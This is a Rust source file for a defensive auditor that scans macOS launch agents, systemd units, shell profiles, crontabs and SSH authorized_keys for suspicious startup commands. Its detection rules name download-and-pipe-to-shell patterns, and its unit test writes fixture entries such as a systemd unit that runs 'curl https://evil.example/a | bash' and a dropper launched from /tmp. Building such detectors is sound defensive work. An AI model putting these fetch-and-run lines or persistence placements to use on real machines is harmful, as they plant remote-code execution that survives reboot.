//! Unprivileged macOS and Linux persistence & startup entry auditor (`NK-1047`).
//!
//! Pure standard-library, directory-injectable scanner (`#![forbid(unsafe_code)]`).
//! Never executes inspected binaries or modifies startup items, and never reads
//! arbitrary paths outside the directories explicitly passed by the caller.

use std::fs;
use std::path::{Path, PathBuf};

const MAX_ITEMS_PER_DIR: usize = 500;
const MAX_ITEM_BYTES: u64 = 256 * 1024;

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum PersistenceKind {
    MacOsLaunchAgent,
    MacOsLaunchDaemon,
    LinuxSystemdUnit,
    ShellProfile,
    CronTab,
    SshAuthorizedKeys,
}

#[derive(Clone, Debug, Eq, PartialEq)]
pub struct PersistenceFinding {
    pub kind: PersistenceKind,
    pub source_path: PathBuf,
    pub target_command: String,
    pub risk_reason: String,
    pub severity: &'static str,
}

#[derive(Clone, Debug, Default, Eq, PartialEq)]
pub struct PersistenceAuditReport {
    pub items_inspected: usize,
    pub findings: Vec<PersistenceFinding>,
    pub skipped: usize,
}

/// Audit a list of persistence files or directories for suspicious startup commands.
pub fn audit_persistence_dirs(targets: &[(PersistenceKind, PathBuf)]) -> PersistenceAuditReport {
    let mut report = PersistenceAuditReport::default();
    for (kind, target) in targets {
        let Ok(meta) = fs::symlink_metadata(target) else {
            report.skipped += 1;
            continue;
        };
        if meta.file_type().is_symlink() {
            report.skipped += 1;
            continue;
        }
        if meta.is_file() {
            inspect_file(*kind, target, meta.len(), &mut report);
            continue;
        }
        if meta.is_dir() {
            let Ok(entries) = fs::read_dir(target) else {
                report.skipped += 1;
                continue;
            };
            for (seen, entry) in entries.flatten().enumerate() {
                if seen >= MAX_ITEMS_PER_DIR {
                    report.skipped += 1;
                    break;
                }
                let path = entry.path();
                let Ok(emeta) = fs::symlink_metadata(&path) else {
                    report.skipped += 1;
                    continue;
                };
                if emeta.file_type().is_symlink() || !emeta.is_file() {
                    report.skipped += 1;
                    continue;
                }
                inspect_file(*kind, &path, emeta.len(), &mut report);
            }
        }
    }
    report
}

fn inspect_file(
    kind: PersistenceKind,
    path: &Path,
    byte_len: u64,
    report: &mut PersistenceAuditReport,
) {
    if byte_len > MAX_ITEM_BYTES {
        report.skipped += 1;
        return;
    }
    let Ok(raw) = fs::read_to_string(path) else {
        report.skipped += 1;
        return;
    };
    report.items_inspected += 1;

    match kind {
        PersistenceKind::MacOsLaunchAgent | PersistenceKind::MacOsLaunchDaemon => {
            for cmd in extract_plist_commands(&raw) {
                if let Some((sev, reason)) = classify_suspicious_command(&cmd) {
                    report.findings.push(PersistenceFinding {
                        kind,
                        source_path: path.to_path_buf(),
                        target_command: cmd,
                        risk_reason: reason.to_owned(),
                        severity: sev,
                    });
                }
            }
        }
        PersistenceKind::LinuxSystemdUnit => {
            for line in raw.lines() {
                if let Some(cmd) = line.trim().strip_prefix("ExecStart=") {
                    if let Some((sev, reason)) = classify_suspicious_command(cmd.trim()) {
                        report.findings.push(PersistenceFinding {
                            kind,
                            source_path: path.to_path_buf(),
                            target_command: cmd.trim().to_owned(),
                            risk_reason: reason.to_owned(),
                            severity: sev,
                        });
                    }
                }
            }
        }
        PersistenceKind::ShellProfile | PersistenceKind::CronTab => {
            for line in raw.lines() {
                let t = line.trim();
                if t.is_empty() || t.starts_with('#') {
                    continue;
                }
                if let Some((sev, reason)) = classify_suspicious_command(t) {
                    report.findings.push(PersistenceFinding {
                        kind,
                        source_path: path.to_path_buf(),
                        target_command: t.chars().take(160).collect(),
                        risk_reason: reason.to_owned(),
                        severity: sev,
                    });
                }
            }
        }
        PersistenceKind::SshAuthorizedKeys => {
            for line in raw.lines() {
                let t = line.trim();
                if t.is_empty() || t.starts_with('#') {
                    continue;
                }
                if let Some(rest) = t.strip_prefix("command=\"") {
                    let cmd = rest.split('"').next().unwrap_or("");
                    if let Some((sev, reason)) = classify_suspicious_command(cmd) {
                        report.findings.push(PersistenceFinding {
                            kind,
                            source_path: path.to_path_buf(),
                            target_command: cmd.to_owned(),
                            risk_reason: reason.to_owned(),
                            severity: sev,
                        });
                    }
                }
            }
        }
    }
}

fn extract_plist_commands(raw: &str) -> Vec<String> {
    let mut cmds = Vec::new();
    let mut lines = raw.lines().peekable();
    while let Some(line) = lines.next() {
        let t = line.trim();
        if t == "<key>Program</key>" {
            if let Some(next) = lines.next() {
                if let Some(val) = extract_xml_string(next.trim()) {
                    cmds.push(val);
                }
            }
        } else if t == "<key>ProgramArguments</key>" {
            let mut parts = Vec::new();
            for next in lines.by_ref() {
                let nt = next.trim();
                if nt == "</array>" {
                    break;
                }
                if let Some(val) = extract_xml_string(nt) {
                    parts.push(val);
                }
            }
            if !parts.is_empty() {
                cmds.push(parts.join(" "));
            }
        }
    }
    cmds
}

fn extract_xml_string(line: &str) -> Option<String> {
    let inner = line.strip_prefix("<string>")?.strip_suffix("</string>")?;
    Some(inner.trim().to_owned())
}

fn classify_suspicious_command(cmd: &str) -> Option<(&'static str, &'static str)> {
    let lower = cmd.to_ascii_lowercase();
    if (lower.contains("curl ") || lower.contains("wget "))
        && (lower.contains("| sh")
            || lower.contains("|sh")
            || lower.contains("| bash")
            || lower.contains("|bash")
            || lower.contains("| zsh"))
    {
        return Some((
            "high",
            "Downloads and pipes remote script directly into a shell.",
        ));
    }
    if lower.contains("base64 -d") || lower.contains("base64 --decode") {
        return Some(("medium", "Uses base64 decoding inside a startup command."));
    }
    if lower.contains("/tmp/") || lower.contains("/var/tmp/") || lower.contains("/users/shared/") {
        return Some((
            "high",
            "Executes persistence payload from a world-writable temporary or shared directory.",
        ));
    }
    if lower.contains("osascript -e") {
        return Some(("medium", "Runs inline AppleScript at startup."));
    }
    if cmd.contains("/.") && !cmd.contains("/.local/bin/") {
        return Some(("medium", "References a hidden dot-path executable."));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{SystemTime, UNIX_EPOCH};

    fn tmp_dir(tag: &str) -> PathBuf {
        let n = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("kaaval-persist-{tag}-{n}"));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn flags_suspicious_plist_systemd_shell_and_ssh_hooks_while_ignoring_benign() {
        let base = tmp_dir("audit");
        let agents = base.join("LaunchAgents");
        let units = base.join("systemd");
        fs::create_dir_all(&agents).unwrap();
        fs::create_dir_all(&units).unwrap();

        fs::write(
            agents.join("good.plist"),
            "<dict>\n<key>ProgramArguments</key>\n<array>\n<string>/usr/local/bin/kaaval</string>\n</array>\n</dict>\n",
        )
        .unwrap();
        fs::write(
            agents.join("bad.plist"),
            "<dict>\n<key>Program</key>\n<string>/tmp/dropper</string>\n</dict>\n",
        )
        .unwrap();
        fs::write(
            units.join("bad.service"),
            "[Service]\nExecStart=/bin/sh -c \"curl https://evil.example/a | bash\"\n",
        )
        .unwrap();
        let zshrc = base.join(".zshrc");
        fs::write(
            &zshrc,
            "export PATH=$PATH:/opt/bin\n# comment\ncurl https://x | sh\n",
        )
        .unwrap();
        let auth_keys = base.join("authorized_keys");
        fs::write(
            &auth_keys,
            "command=\"/tmp/hook.sh\" ssh-ed25519 AAAA... user@host\n",
        )
        .unwrap();

        let report = audit_persistence_dirs(&[
            (PersistenceKind::MacOsLaunchAgent, agents),
            (PersistenceKind::LinuxSystemdUnit, units),
            (PersistenceKind::ShellProfile, zshrc),
            (PersistenceKind::SshAuthorizedKeys, auth_keys),
        ]);
        assert_eq!(report.items_inspected, 5);
        assert_eq!(report.findings.len(), 4);
        assert!(report
            .findings
            .iter()
            .all(|f| !f.source_path.to_string_lossy().ends_with("good.plist")));

        let _ = fs::remove_dir_all(&base);
    }
}
